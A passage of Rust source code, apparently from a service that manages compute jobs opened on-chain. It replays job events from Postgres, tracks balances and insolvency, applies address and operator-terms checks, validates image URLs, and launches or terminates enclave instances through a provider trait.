use std::collections::{HashMap, HashSet};
use std::future::Future;
use std::sync::{Arc, Mutex};

use alloy_primitives::U256;
use anyhow::{anyhow, Context, Result};
use base64::prelude::BASE64_STANDARD;
use base64::Engine;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sqlx::postgres::PgPoolOptions;
use sqlx::{FromRow, PgPool, Type};
use tokio::sync::mpsc::{self, Sender};
use tokio::sync::watch;
use tokio::time::sleep;
use tokio::time::{Duration, Instant};
use tracing::{error, info, info_span, warn, Instrument};

use crate::terms::{JobTermsState, JobTermsStatus, TermsDecision, TermsGate};

// IMPORTANT: do not import SystemTime, use a SystemContext

// Trait to encapsulate behavior that should be simulated in tests
trait SystemContext {
    fn now_timestamp(&self) -> Duration;
}

struct RealSystemContext {}

impl SystemContext for RealSystemContext {
    fn now_timestamp(&self) -> Duration {
        use std::time::SystemTime;
        SystemTime::now()
            .duration_since(SystemTime::UNIX_EPOCH)
            .unwrap()
    }
}

// Basic architecture:
// One future listening to new jobs
// Each job has its own future managing its lifetime

// Identify jobs not only by the id, but also by the operator, contract and the chain
// This is needed to cleanly support multiple operators/contracts/chains at the infra level
#[derive(Clone)]
pub struct JobId {
    pub id: String,
    pub operator: String,
    pub contract: String,
    pub chain: String,
}

pub trait InfraProvider {
    fn spin_up(
        &mut self,
        job: &JobId,
        instance_type: &str,
        family: &str,
        region: &str,
        req_mem: i64,
        req_vcpu: i32,
        bandwidth: u64,
        image_url: &str,
        debug: bool,
        init_params: &[u8],
    ) -> impl Future<Output = Result<()>> + Send;

    fn spin_down(&mut self, job: &JobId, region: &str) -> impl Future<Output = Result<()>> + Send;

    fn get_job_ip(&self, job: &JobId, region: &str) -> impl Future<Output = Result<String>> + Send;

    fn check_enclave_running(
        &mut self,
        job: &JobId,
        region: &str,
    ) -> impl Future<Output = Result<bool>> + Send;
}

impl<T> InfraProvider for &mut T
where
    T: InfraProvider + Send + Sync,
{
    async fn spin_up(
        &mut self,
        job: &JobId,
        instance_type: &str,
        family: &str,
        region: &str,
        req_mem: i64,
        req_vcpu: i32,
        bandwidth: u64,
        image_url: &str,
        debug: bool,
        init_params: &[u8],
    ) -> Result<()> {
        (**self)
            .spin_up(
                job,
                instance_type,
                family,
                region,
                req_mem,
                req_vcpu,
                bandwidth,
                image_url,
                debug,
                init_params,
            )
            .await
    }

    async fn spin_down(&mut self, job: &JobId, region: &str) -> Result<()> {
        (**self).spin_down(job, region).await
    }

    async fn get_job_ip(&self, job: &JobId, region: &str) -> Result<String> {
        (**self).get_job_ip(job, region).await
    }

    async fn check_enclave_running(&mut self, job: &JobId, region: &str) -> Result<bool> {
        (**self).check_enclave_running(job, region).await
    }
}

#[derive(Serialize, Deserialize, Debug, Clone, PartialEq)]
pub struct RateCard {
    pub instance: String,
    pub min_rate: U256,
    pub cpu: u32,
    pub memory: u32,
    pub arch: String,
}

#[derive(Serialize, Deserialize, Debug, Clone, PartialEq)]
pub struct RegionalRates {
    pub region: String,
    pub rate_cards: Vec<RateCard>,
}

#[derive(Serialize, Deserialize, Debug, Clone, PartialEq)]
pub struct GBRateCard {
    pub region: String,
    pub region_code: String,
    pub rate: U256,
}

#[derive(Clone, Debug, Type)]
#[sqlx(type_name = "event_name", rename_all = "PascalCase")]
pub enum JobEventName {
    Opened,
    Closed,
    Deposited,
    Settled,
    MetadataUpdated,
    Withdrew,
    ReviseRateInitiated,
    ReviseRateCancelled,
    ReviseRateFinalized,
}

#[derive(Debug, FromRow)]
pub struct JobEvent {
    pub id: i64,
    pub job_id: String,
    pub event_name: JobEventName,
    pub event_data: Value,
}

#[derive(Debug, Deserialize)]
pub struct JobOpened {
    pub job_id: String,
    pub owner: String,
    pub provider: String,
    pub metadata: String,
    pub rate: U256,
    pub balance: U256,
    pub timestamp: i64,
}

#[derive(Debug, Deserialize)]
pub struct JobClosed {
    pub job_id: String,
}

#[derive(Debug, Deserialize)]
pub struct JobDeposited {
    pub job_id: String,
    pub from: String,
    pub amount: U256,
}

#[derive(Debug, Deserialize)]
pub struct JobSettled {
    pub job_id: String,
    pub amount: U256,
    pub timestamp: i64,
}

#[derive(Debug, Deserialize)]
pub struct JobMetadataUpdated {
    pub job_id: String,
    pub new_metadata: String,
}

#[derive(Debug, Deserialize)]
pub struct JobWithdrew {
    pub job_id: String,
    pub to: String,
    pub amount: U256,
}

#[derive(Debug, Deserialize)]
pub struct JobReviseRateInitiated {
    pub job_id: String,
    pub new_rate: U256,
}

#[derive(Debug, Deserialize)]
pub struct JobReviseRateCancelled {
    pub job_id: String,
}

#[derive(Debug, Deserialize)]
pub struct JobReviseRateFinalized {
    pub job_id: String,
    pub new_rate: U256,
}

#[derive(Debug)]
pub enum DecodedJobEvent {
    Opened(JobOpened),
    Closed(JobClosed),
    Deposited(JobDeposited),
    Withdrew(JobWithdrew),
    Settled(JobSettled),
    ReviseRateInitiated(JobReviseRateInitiated),
    ReviseRateCancelled(JobReviseRateCancelled),
    ReviseRateFinalized(JobReviseRateFinalized),
    MetadataUpdated(JobMetadataUpdated),
}

#[derive(PartialEq, Debug)]
enum JobResult {
    // success
    Success,
    // done, should still terminate instance, if any
    Done,
    // error, should terminate instance, if any
    Failed,
    // error, likely internal bug, exit but do not terminate instance
    Internal,
}

// number of events fetched from the db in one go
const EVENT_BATCH_SIZE: i64 = 1000;

pub async fn run(
    infra_provider: impl InfraProvider + Send + Sync + Clone + 'static,
    db_url: String,
    regions: &'static [String],
    rates: &'static [RegionalRates],
    gb_rates: &'static [GBRateCard],
    address_whitelist: &'static [String],
    address_blacklist: &'static [String],
    extra_decimals: i64,
    // without job_id.id set
    job_id: JobId,
    job_registry: JobRegistry,
    terms: Option<Arc<dyn TermsGate>>,
) {
    let mut backoff = 1;

    // connection level loop
    // start from scratch in case of connection errors
    // trying to implicitly resume connections can cause issues

    let mut last_processed_id: i64 = -1;

    // events are replayed from the beginning of the table on start
    // job managers must not act on a job (insolvency, launches, terminations) while only
    // a part of its stored events have been delivered, e.g. a job which was opened with
    // little balance and topped up later looks insolvent until its deposits are processed
    // this is set once the reader has delivered everything that was stored
    let (caught_up_tx, caught_up_rx) = watch::channel(false);
    // whether the last fetch was a full batch, i.e. there might be more events waiting
    let mut full_batch = false;

    loop {
        info!("Connecting to DB endpoint...");
        let db_pool = match PgPoolOptions::new()
            .connect(&db_url)
            .await
            .context("failed to connect to the provided db url")
        {
            Ok(pool) => pool,
            Err(err) => {
                error!(?err, "DB connection error");
                // exponential backoff on connection errors
                sleep(Duration::from_secs(backoff)).await;
                backoff *= 2;
                if backoff > 128 {
                    backoff = 128;
                }
                continue;
            }
        };
        info!("Connected to DB endpoint");

        'run: loop {
            // do not wait between batches while catching up
            if !full_batch {
                sleep(Duration::from_secs(5)).await;
            }

            let mut attempts = 5;
            let mut delay = 100;

            let job_events;

            loop {
                match fetch_job_events(&db_pool, last_processed_id).await {
                    Ok(events) => {
                        job_events = events;
                        break;
                    }
                    Err(err) => {
                        error!(?err, "DB fetch error");

                        if attempts == 0 {
                            break 'run;
                        }

                        sleep(Duration::from_millis(delay)).await;
                        delay *= 2;
                        attempts -= 1;
                    }
                }
            }

            full_batch = job_events.len() as i64 >= EVENT_BATCH_SIZE;

            for event in job_events {
                let sender = match event.event_name {
                    JobEventName::Opened => {
                        info!(?event.job_id, "New job");

                        // prepare with correct job id
                        let mut job_id = job_id.clone();
                        job_id.id = event.job_id.clone();

                        // Skip if this job has already been terminated
                        if job_registry.is_job_terminated(&job_id.id) {
                            info!("Skipping already terminated job: {}", job_id.id);
                            last_processed_id = event.id;
                            continue;
                        }

                        if job_registry
                            .active_jobs
                            .lock()
                            .unwrap()
                            .contains_key(&job_id.id)
                        {
                            info!("Skipping already running job: {}", job_id.id);
                            last_processed_id = event.id;
                            continue;
                        }

                        let (tx, rx) = mpsc::channel::<JobEvent>(100);
                        job_registry
                            .active_jobs
                            .lock()
                            .unwrap()
                            .insert(job_id.id.clone(), tx.clone());

                        tokio::spawn(
                            job_manager(
                                RealSystemContext {},
                                rx,
                                infra_provider.clone(),
                                job_id,
                                regions,
                                3,
                                rates,
                                gb_rates,
                                address_whitelist,
                                address_blacklist,
                                extra_decimals,
                                job_registry.clone(),
                                caught_up_rx.clone(),
                                terms.clone(),
                            )
                            .instrument(info_span!(parent: None, "job", ?event.job_id)),
                        );

                        Some(tx)
                    }
                    _ => {
                        let guard = job_registry.active_jobs.lock().unwrap();
                        guard.get(&event.job_id).cloned()
                    }
                };

                let event_id = event.id;

                if let Some(sender) = sender {
                    if let Err(err) = sender.send(event).await {
                        // should not happen in reality
                        // TODO: add handling (likely random panic in the job manager)
                        error!(?err, "Channel sender error");
                        break 'run;
                    }
                }

                last_processed_id = event_id;
            }

            if !full_batch && !*caught_up_tx.borrow() {
                info!("Reached the end of stored events");
                caught_up_tx.send_replace(true);
            }
        }
    }
}

async fn fetch_job_events(
    pool: &PgPool,
    last_processed_id: i64,
) -> Result<Vec<JobEvent>, sqlx::Error> {
    let events = sqlx::query_as::<_, JobEvent>(
        r#"
        SELECT id, job_id, event_name, event_data
        FROM job_events
        WHERE id > $1
        ORDER BY id ASC
        LIMIT $2
        "#,
    )
    .bind(last_processed_id)
    .bind(EVENT_BATCH_SIZE)
    .fetch_all(pool)
    .await?;

    Ok(events)
}

// manage the complete lifecycle of a job
async fn job_manager(
    context: impl SystemContext + Send + Sync,
    mut events_stream: mpsc::Receiver<JobEvent>,
    mut infra_provider: impl InfraProvider + Send + Sync,
    job_id: JobId,
    allowed_regions: &[String],
    aws_delay_duration: u64,
    rates: &[RegionalRates],
    gb_rates: &[GBRateCard],
    address_whitelist: &[String],
    address_blacklist: &[String],
    extra_decimals: i64,
    job_registry: JobRegistry,
    // false while stored events are still being replayed, see run()
    mut caught_up: watch::Receiver<bool>,
    terms: Option<Arc<dyn TermsGate>>,
) -> JobResult {
    // set if the other end goes away, nothing would ever signal us in that case
    let mut reader_gone = false;

    let mut state = JobState::new(
        &context,
        job_id.clone(),
        aws_delay_duration,
        allowed_regions,
    );
    state.terms = terms.clone();

    // acceptances and terms file reloads
    let mut terms_changes = terms.as_ref().map(|t| t.changes());

    // usually tracks the result of the last log processed
    let mut job_result = JobResult::Success;

    let mut cur_id: i64 = -1;

    // The processing loop follows this:
    // Keep processing events till you hit an unsuccessful processing
    // If result is Retry or Internal, these are likely RPC issues and bugs
    // Hence just break out, the parent function handles retrying
    // If result is Done, the job is naturally "done", schedule termination
    // If result is Failed, the job ran into a user error, schedule termination
    // If job is insolvent, schedule termination
    // Once job is successfully terminated, break out
    // Insolvency and heartbeats only matter when job is not already scheduled for termination
    // While stored events are being replayed, only events are processed, the rest is held
    // back till the job has seen its full history
    'event: loop {
        let replaying = !reader_gone && !*caught_up.borrow();

        // compute time to insolvency
        let insolvency_duration = state.insolvency_duration(extra_decimals);
        info!(duration = insolvency_duration.as_secs(), "Insolvency after");

        let aws_delay_timeout = state
            .infra_change_time
            .saturating_duration_since(Instant::now());

        // time till the next terms version takes effect
        let terms_timeout = state.terms_change_duration();
        let terms_checks = !replaying && job_result == JobResult::Success && state.owner.is_some();
        let terms_timer = terms_checks && terms_timeout.is_some();
        let terms_timeout = terms_timeout.unwrap_or_default();
        let terms_watch = terms_checks && terms_changes.is_some();
        let heartbeat = !replaying && !state.infra_change_scheduled && state.terms_hold.is_none();

        // NOTE: some stuff like cargo fmt does not work inside this macro
        // extract as much stuff as possible outside it
        tokio::select! {
            // order matters
            // first process all logs because they might end up closing the job
            // then process insolvency because it might end up closing the job
            // then infra changes
            // then heartbeat
            // this ensures that any log which results in a job getting closed or insolvent
            // is given priority and the job is terminated even if other infra changes are
            // scheduled
            biased;

            // keep processing logs till the processing is successful
            log = events_stream.recv(), if job_result == JobResult::Success => {
                job_result = match log {
                    Some(log) => {
                        if log.id <= cur_id {
                            return JobResult::Success;
                        }

                        cur_id = log.id;

                        match parse_event(log.event_name, log.event_data) {
                            Ok(event) => state.process_event(event, rates, gb_rates, address_whitelist, address_blacklist),
                            Err(result) => result
                        }
                    }
                    None => JobResult::Internal,
                };

                match job_result {
                    // just proceed
                    JobResult::Success => {},
                    // terminate
                    JobResult::Done => {
                        state.schedule_termination(0);
                    },
                    // terminate
                    JobResult::Failed => {
                        state.schedule_termination(0);
                    },
                    // break
                    JobResult::Internal => break 'event,
                };
            }

            // wait for the replay to finish
            // events sent before the signal are already in the channel and get picked up
            // above before anything below runs
            res = caught_up.changed(), if replaying => {
                if res.is_err() {
                    reader_gone = true;
                }
            }

            // insolvency check
            // enable when processing is successful
            () = sleep(insolvency_duration), if !replaying && job_result == JobResult::Success => {
                state.handle_insolvency();
                job_result = JobResult::Done;
            }

            // aws delayed spin up check
            // should only happen if scheduled
            () = sleep(aws_delay_timeout), if !replaying && state.infra_change_scheduled => {
                let res = state.change_infra(&mut infra_provider).await;
                // a job stopped for terms keeps its manager, it is relaunched once accepted
                if res && !state.infra_state && (job_result != JobResult::Success || state.terms_hold.is_none()) {
                    // successful termination, exit
                    break 'event;
                }
            }

            // a new terms version takes effect
            () = sleep(terms_timeout), if terms_timer => {
                state.terms_due = None;
                state.terms_check(false);
            }

            // acceptance stored or terms reloaded
            res = async { terms_changes.as_mut().unwrap().changed().await }, if terms_watch => {
                if res.is_err() {
                    terms_changes = None;
                } else {
                    // the versions may have changed, wait for the next one from now
                    state.terms_due = None;
                    state.terms_check(false);
                }
            }

            // running instance heartbeat check
            // should only happen if infra change is not scheduled
            // and not while the job is stopped for terms
            () = sleep(Duration::from_secs(5)), if heartbeat => {
                state.heartbeat_check(&mut infra_provider).await;
            }
        }
    }

    if let Some(terms) = &terms {
        terms.report(&job_id.id, None);
    }

    if job_result == JobResult::Done || job_result == JobResult::Failed {
        job_registry.add_terminated_job(job_id.id.clone());
    }

    job_registry.remove_active_job(job_id.id);

    job_result
}

fn parse_event(event_name: JobEventName, event_data: Value) -> Result<DecodedJobEvent, JobResult> {
    match event_name {
        JobEventName::Opened => Ok(DecodedJobEvent::Opened(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "OPENED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::Closed => Ok(DecodedJobEvent::Closed(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "CLOSED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::Deposited => Ok(DecodedJobEvent::Deposited(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "DEPOSITED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::Settled => Ok(DecodedJobEvent::Settled(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "SETTLED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::MetadataUpdated => Ok(DecodedJobEvent::MetadataUpdated(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "METADATA_UPDATED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::Withdrew => Ok(DecodedJobEvent::Withdrew(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "WITHDREW: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::ReviseRateInitiated => Ok(DecodedJobEvent::ReviseRateInitiated(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "JOB_REVISE_RATE_INITIATED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::ReviseRateCancelled => Ok(DecodedJobEvent::ReviseRateCancelled(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "JOB_REVISE_RATE_CANCELLED: Decode failure")).map_err(|_| JobResult::Internal)?)),
        JobEventName::ReviseRateFinalized => Ok(DecodedJobEvent::ReviseRateFinalized(serde_json::from_value(event_data.clone()).inspect_err(|err| error!(?err, data = ?event_data, "JOB_REVISE_RATE_FINALIZED: Decode failure")).map_err(|_| JobResult::Internal)?)),
    }
}

// The image url comes from job metadata and ends up in a command on the job host
// It is quoted there, this is a second line of defence and gives a clean rejection
// Allows http(s) urls made of unreserved characters and the usual url delimiters,
// anything else has to be percent encoded
pub fn validate_image_url(url: &str) -> Result<()> {
    if url.len() > 2048 {
        return Err(anyhow!("url is too long"));
    }

    let Some(rest) = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
    else {
        return Err(anyhow!("url is not http or https"));
    };

    if rest.is_empty() {
        return Err(anyhow!("url has no host"));
    }

    if let Some(c) = url
        .chars()
        .find(|c| !c.is_ascii_alphanumeric() && !"-._~:/?#[]@%&=+,".contains(*c))
    {
        return Err(anyhow!("url has unsupported character {c:?}"));
    }

    Ok(())
}

// bandwidth in kbit/s bought by the part of the rate above the instance min rate
// zero if nothing is left over or the region has no usable bandwidth rate,
// the infra provider applies its own floor in that case
fn compute_bandwidth(rate: U256, min_rate: U256, region: &str, gb_rates: &[GBRateCard]) -> u64 {
    let Some(gb_cost) = gb_rates
        .iter()
        .find(|entry| entry.region_code == region)
        .map(|entry| entry.rate)
    else {
        return 0;
    };

    if gb_cost.is_zero() {
        return 0;
    }

    (rate
        .saturating_sub(min_rate)
        .saturating_mul(U256::from(1024 * 1024 * 8))
        / gb_cost)
        .saturating_to::<u64>()
}

fn whitelist_blacklist_check(
    owner: String,
    address_whitelist: &[String],
    address_blacklist: &[String],
) -> bool {
    // check whitelist
    if !address_whitelist.is_empty() {
        info!("Checking address whitelist...");
        if address_whitelist.iter().any(|s| s == &owner) {
            info!("ADDRESS ALLOWED!");
        } else {
            info!("ADDRESS NOT ALLOWED!");
            return false;
        }
    }

    // check blacklist
    if !address_blacklist.is_empty() {
        info!("Checking address blacklist...");
        if address_blacklist.iter().any(|s| s == &owner) {
            info!("ADDRESS NOT ALLOWED!");
            return false;
        } else {
            info!("ADDRESS ALLOWED!");
        }
    }

    true
}

struct JobState<'a> {
    // NOTE: not sure if dyn is a good idea, revisit later
    context: &'a (dyn SystemContext + Send + Sync),

    job_id: JobId,
    launch_delay: u64,
    allowed_regions: &'a [String],

    balance: U256,
    last_settled: Duration,
    rate: U256,
    original_rate: U256,
    family: String,
    min_rate: U256,
    bandwidth: u64,
    eif_url: String,
    instance_type: String,
    region: String,
    req_vcpus: i32,
    req_mem: i64,
    debug: bool,
    init_params: Box<[u8]>,

    // whether instance should exist or not
    infra_state: bool,
    // how long to wait for infra change
    infra_change_time: Instant,
    // whether to schedule change
    infra_change_scheduled: bool,

    // operator terms, None when not configured
    terms: Option<Arc<dyn TermsGate>>,
    // set by the open event, lowercase
    owner: Option<String>,
    opened_at: u64,
    // terms sha256 from the metadata at open time
    metadata_terms: Option<String>,
    // set while the job is held back for terms, no instance runs then
    terms_hold: Option<TermsHold>,
    // the effective time of the version this job waits for, kept until it has been judged so
    // that a wake-up for another reason around that second cannot skip it
    terms_due: Option<u64>,
}

#[derive(Clone, Copy, Debug, PartialEq)]
enum TermsHold {
    Refused,
    Stopped { at: u64 },
}

impl<'a> JobState<'a> {
    fn new(
        context: &'a (dyn SystemContext + Send + Sync),
        job_id: JobId,
        launch_delay: u64,
        allowed_regions: &'a [String],
    ) -> JobState<'a> {
        // solvency metrics
        // default of 60s
        JobState {
            context,
            job_id,
            launch_delay,
            allowed_regions,
            balance: U256::from(360),
            last_settled: context.now_timestamp(),
            rate: U256::from(1),
            original_rate: U256::from(1),
            // salmon is the default for jobs (usually old) without any family specified
            family: "salmon".to_owned(),
            min_rate: U256::MAX,
            bandwidth: 0,
            eif_url: String::new(),
            instance_type: "c6a.xlarge".to_string(),
            region: "ap-south-1".to_string(),
            req_vcpus: 2,
            req_mem: 4096,
            debug: false,
            init_params: Box::new([0; 0]),
            infra_state: false,
            infra_change_time: Instant::now(),
            infra_change_scheduled: false,
            terms: None,
            owner: None,
            opened_at: 0,
            metadata_terms: None,
            terms_hold: None,
            terms_due: None,
        }
    }

    // time till the version this job waits for takes effect, zero once it is due
    fn terms_change_duration(&mut self) -> Option<Duration> {
        let terms = self.terms.as_ref()?;
        let now = self.context.now_timestamp().as_secs();
        if self.terms_due.is_none() {
            self.terms_due = terms.next_change_after(now);
        }
        let at = self.terms_due?;
        Some(Duration::from_secs(at.saturating_sub(now)))
    }

    // judge the job against the operator terms and hold it back or let it go
    // returns whether the job may run
    // opening is set while processing the open event, the caller schedules the launch then
    fn terms_check(&mut self, opening: bool) -> bool {
        let (Some(terms), Some(owner)) = (self.terms.clone(), self.owner.clone()) else {
            return true;
        };
        let now = self.context.now_timestamp().as_secs();
        let decision = terms.decide(&owner, self.opened_at, self.metadata_terms.as_deref(), now);

        let (allowed, status) = match decision {
            TermsDecision::Allow { required, warning } => {
                if opening {
                    if let Some(warning) = warning {
                        warn!(
                            id = self.job_id.id,
                            owner, warning, "Terms not enforced for this job"
                        );
                    }
                }
                if self.terms_hold.take().is_some() {
                    info!(id = self.job_id.id, "Terms accepted, relaunching");
                    self.schedule_launch(0);
                }
                (
                    true,
                    JobTermsStatus {
                        state: JobTermsState::Ok,
                        required,
                        stopped_at: None,
                    },
                )
            }
            TermsDecision::Refuse { required, reason } => {
                if self.terms_hold.is_none() {
                    info!(id = self.job_id.id, owner, reason, "Job refused for terms");
                    self.hold_for_terms(TermsHold::Refused);
                }
                (
                    false,
                    JobTermsStatus {
                        state: JobTermsState::RefusedTerms,
                        required,
                        stopped_at: None,
                    },
                )
            }
            TermsDecision::Stop { required, since } => {
                let at = match self.terms_hold {
                    Some(TermsHold::Stopped { at }) => at,
                    // on restarts, the time the version took effect for the job
                    _ if opening => since,
                    _ => now,
                };
                if !matches!(self.terms_hold, Some(TermsHold::Stopped { .. })) {
                    info!(
                        id = self.job_id.id,
                        owner,
                        version = required.version,
                        "Owner has not accepted the terms in effect, stopping"
                    );
                    self.hold_for_terms(TermsHold::Stopped { at });
                }
                (
                    false,
                    JobTermsStatus {
                        state: JobTermsState::StoppedTerms,
                        required: Some(required),
                        stopped_at: Some(at),
                    },
                )
            }
        };

        terms.report(&self.job_id.id, Some(status));
        allowed
    }

    // stop the instance, if any, without ending the job
    fn hold_for_terms(&mut self, hold: TermsHold) {
        let had_hold = self.terms_hold.is_some();
        self.terms_hold = Some(hold);
        if !had_hold {
            // also covers instances left running from before a restart
            self.schedule_termination(0);
        }
    }

    fn insolvency_duration(&self, extra_decimals: i64) -> Duration {
        let now_ts = self.context.now_timestamp();

        if self.rate == U256::ZERO {
            Duration::from_secs(0)
        } else {
            // while a rate revision is pending, rate is the requested rate and original_rate
            // is the one the contract keeps charging till the revision is finalized
            // use the higher of the two so a pending revision to a lower rate does not
            // make the balance look like it lasts longer than it does
            let rate = self.rate.max(self.original_rate);

            // solvent for balance / rate seconds from last_settled with 300s as margin
            Duration::from_secs(
                (self.balance * U256::from(10).pow(U256::from(extra_decimals)) / rate)
                    .saturating_to::<u64>()
                    .saturating_sub(300),
            )
            .saturating_sub(now_ts.saturating_sub(self.last_settled))
        }
    }

    async fn heartbeat_check(&mut self, mut infra_provider: impl InfraProvider) {
        let Ok(is_enclave_running) = infra_provider
            .check_enclave_running(&self.job_id, &self.region)
            .await
            .inspect_err(|err| error!(?err, "Failed to retrieve enclave state"))
        else {
            return;
        };

        if is_enclave_running {
            return;
        }

        info!("Enclave not running, scheduling new launch");
        self.schedule_launch(0);
    }

    fn handle_insolvency(&mut self) {
        info!("INSOLVENCY");
        self.schedule_termination(0);
    }

    fn schedule_launch(&mut self, delay: u64) {
        if self.terms_hold.is_some() {
            info!("Job held for terms, not launching");
            return;
        }
        self.infra_change_scheduled = true;
        self.infra_change_time = Instant::now()
            .checked_add(Duration::from_secs(delay))
            .unwrap();
        self.infra_state = true;
        info!("Instance launch scheduled");
    }

    fn schedule_termination(&mut self, delay: u64) {
        self.infra_change_scheduled = true;
        self.infra_change_time = Instant::now()
            .checked_add(Duration::from_secs(delay))
            .unwrap();
        self.infra_state = false;
        info!("Instance termination scheduled");
    }

    // exists to implement rescheduling of infra changes on errors
    async fn change_infra(&mut self, infra_provider: impl InfraProvider) -> bool {
        let res = self.change_infra_impl(infra_provider).await;
        if res {
            // successful
            self.infra_change_scheduled = false;
        } else {
            // failed, reschedule with small delay
            self.infra_change_time = Instant::now() + Duration::from_secs(2);
        }

        res
    }

    // on errors, return false, will be rescheduled after a short delay
    async fn change_infra_impl(&mut self, mut infra_provider: impl InfraProvider) -> bool {
        if self.infra_state {
            // launch mode
            let res = infra_provider
                .spin_up(
                    &self.job_id,
                    self.instance_type.as_str(),
                    self.family.as_str(),
                    &self.region,
                    self.req_mem,
                    self.req_vcpus,
                    self.bandwidth,
                    &self.eif_url,
                    self.debug,
                    &self.init_params,
                )
                .await;
            if let Err(err) = res {
                error!(?err, "Instance launch failed");
                return false;
            }

            true
        } else {
            // terminate mode
            if !self.allowed_regions.contains(&self.region) {
                // instances are only ever launched in allowed regions
                // nothing to terminate, and the provider has no client for this region
                info!(self.region, "Region not supported, nothing to terminate");
                return true;
            }

            let res = infra_provider.spin_down(&self.job_id, &self.region).await;
            if let Err(err) = res {
                error!(?err, "Failed to terminate instance");
                return false;
            }

            true
        }
    }

    // return
    // JobResult::Success on successful processing of a log
    // JobResult::Done on successful processing of a log which ends a job
    // JobResult::Failed on unrecoverable errors
    // JobResult::Internal on internal errors, usually bugs
    pub fn process_event(
        &mut self,
        event: DecodedJobEvent,
        rates: &[RegionalRates],
        gb_rates: &[GBRateCard],
        address_whitelist: &[String],
        address_blacklist: &[String],
    ) -> JobResult {
        info!(event = ?event, "New event");

        // NOTE: jobs should be killed fully if any individual event would kill it
        // regardless of future events
        // helps preserve consistency on restarts where events are procesed all at once
        // e.g. do not spin up if job goes below min_rate and then goes above min_rate

        match event {
            DecodedJobEvent::Opened(event) => {
                info!(
                    id = event.job_id,
                    event.metadata,
                    rate = event.rate.to_string(),
                    balance = event.balance.to_string(),
                    timestamp = event.timestamp.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "OPENED",
                );

                // update solvency metrics
                self.balance = event.balance;
                self.rate = event.rate;
                self.original_rate = event.rate;
                self.last_settled = Duration::from_secs(if event.timestamp < 0 {
                    0
                } else {
                    event.timestamp as u64
                });

                if let Err(err) = self.decode_metadata(event.metadata, false) {
                    error!(id = event.job_id, ?err);
                    return JobResult::Failed;
                }

                if !self.allowed_regions.contains(&self.region) {
                    error!(
                        id = event.job_id,
                        self.region, "Region not supported, exiting job"
                    );
                    return JobResult::Failed;
                }

                self.owner = Some(event.owner.to_lowercase());
                self.opened_at = event.timestamp.max(0) as u64;

                // blacklist whitelist check
                let allowed =
                    whitelist_blacklist_check(event.owner, address_whitelist, address_blacklist);
                if !allowed {
                    // blacklisted or not whitelisted address
                    return JobResult::Done;
                }

                let mut supported = false;
                for entry in rates {
                    if entry.region == self.region {
                        for card in &entry.rate_cards {
                            if card.instance == self.instance_type {
                                self.min_rate = card.min_rate;
                                supported = true;
                                break;
                            }
                        }
                        break;
                    }
                }

                if !supported {
                    error!(
                        id = event.job_id,
                        self.instance_type, "Instance type not supported",
                    );
                    return JobResult::Failed;
                }

                info!(
                    id = event.job_id,
                    self.instance_type,
                    rate = self.min_rate.to_string(),
                    "MIN RATE",
                );

                // launch only if rate is more than min
                if self.rate >= self.min_rate {
                    self.bandwidth =
                        compute_bandwidth(self.rate, self.min_rate, &self.region, gb_rates);
                    // operator terms, a held job stays open but is not launched
                    if self.terms_check(true) {
                        self.schedule_launch(self.launch_delay);
                    }
                    JobResult::Success
                } else {
                    JobResult::Done
                }
            }
            DecodedJobEvent::Settled(event) => {
                info!(
                    id = event.job_id,
                    amount = event.amount.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "SETTLED",
                );
                // update solvency metrics
                self.balance -= event.amount;
                self.last_settled = Duration::from_secs(if event.timestamp < 0 {
                    0
                } else {
                    event.timestamp as u64
                });
                info!(
                    id = event.job_id,
                    amount = event.amount.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "SETTLED",
                );

                JobResult::Success
            }
            DecodedJobEvent::Closed(_) => JobResult::Done,
            DecodedJobEvent::Deposited(event) => {
                info!(
                    id = event.job_id,
                    amount = event.amount.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "DEPOSITED",
                );
                // update solvency metrics
                self.balance += event.amount;
                info!(
                    id = event.job_id,
                    amount = event.amount.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "DEPOSITED",
                );

                JobResult::Success
            }
            DecodedJobEvent::Withdrew(event) => {
                info!(
                    id = event.job_id,
                    amount = event.amount.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "WITHDREW",
                );
                // update solvency metrics
                self.balance -= event.amount;
                info!(
                    id = event.job_id,
                    amount = event.amount.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "WITHDREW",
                );

                JobResult::Success
            }
            DecodedJobEvent::ReviseRateInitiated(event) => {
                info!(
                    id = event.job_id,
                    self.original_rate = self.original_rate.to_string(),
                    rate = self.rate.to_string(),
                    balance = self.balance.to_string(),
                    last_settled = self.last_settled.as_secs(),
                    "JOB_REVISE_RATE_INITIATED",
                );
                self.original_rate = self.rate;
                self.rate = event.new_rate;
                if self.rate < self.min_rate {
                    info!(
                        id = event.job_id,
                        "Revised job rate below min rate, shut down"
                    );
                    return JobResult::Done;
                }
                info!(
                    id = event.job_id,
                    self.original_rate = self.original_rate.to_string(),
